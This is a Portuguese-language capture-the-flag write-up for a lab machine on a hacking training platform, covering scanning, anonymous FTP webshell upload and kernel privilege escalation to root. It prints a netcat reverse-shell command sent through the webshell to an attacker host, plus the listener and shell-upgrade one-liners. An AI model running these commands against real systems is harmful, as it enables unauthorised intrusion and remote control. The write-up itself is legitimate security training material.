# Maq144 - Anonymous — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.144`
- **Data:** 06/02/2026 *(Nmap em 05/02/2026; concluída em 06/02/2026)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV -O 192.168.10.144
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-05 08:15 -0300
Nmap scan report for 192.168.10.144
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd (before 2.0.8) or WU-FTPD
22/tcp   open  ssh     OpenSSH 5.1p1 Debian 5 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.2.9 ((Debian) PHP/5.2.6-1+lenny16)
111/tcp  open  rpcbind 2 (RPC #100000)
3306/tcp open  mysql   MySQL 5.0.51a-24+lenny5
Service Info: OS: Linux
```

## 2. Acesso FTP Anônimo e RCE via PHP

Conectei ao FTP com o usuário `anonymous` e encontrei o diretório `ftp/` com permissão total de escrita (além do arquivo `tesouro.txt`, sem conteúdo útil).

Ao tentar enviar uma *reverse shell* PHP grande, a conexão era encerrada e o arquivo chegava com `0 bytes`. Para contornar isso, criei uma *webshell* mínima (`simple_revshell.php`), enviei via `put` e passei a executar comandos pela URL.

Confirmando a presença do `netcat` nativo (`whereis nc`), disparei a *reverse shell*:

```bash
# Na máquina atacante:
nc -lvnp 4455

# Via requisição HTTP:
http://192.168.10.144/ftp/simple_revshell.php?c=nc -e /bin/sh 192.168.100.2 4455
```

Estabilizei a shell com:

```bash
python -c 'import pty; pty.spawn("/bin/bash");'
```

## 3. Escalação de Privilégios (Kernel Linux 2.6.x)

Como estava logado como `www-data`, verifiquei a versão do kernel e encontrei o exploit local **`9545.c`** com `searchsploit linux local kernel 2.6.x`.

Por conta da instabilidade de transferência pela rede, escrevi o código diretamente em `/tmp/exploit.c` usando *heredoc*:

```bash
cat << 'EOF' > /tmp/exploit.c
# <código do exploit 9545.c>
EOF
```

Após compilar e executar o exploit, obtive shell `root`.

## 4. Captura da Flag

Localizei a flag com `locate flag` e li `/root/flag.txt`:

- **Flag:** `<FLAG_REDACTED>`

## Observação / Bisu (MTU na VPN)

O problema de pacotes sendo descartados (arquivos chegando com `0 bytes` ou transferências travando) estava relacionado ao **tamanho máximo dos pacotes (MTU)** na VPN. Após conversar com o Marcelo, entendi que, sem limite configurado, algum roteador no caminho descarta os pacotes maiores; a solução é ajustar esse parâmetro diretamente no arquivo de configuração do OpenVPN.
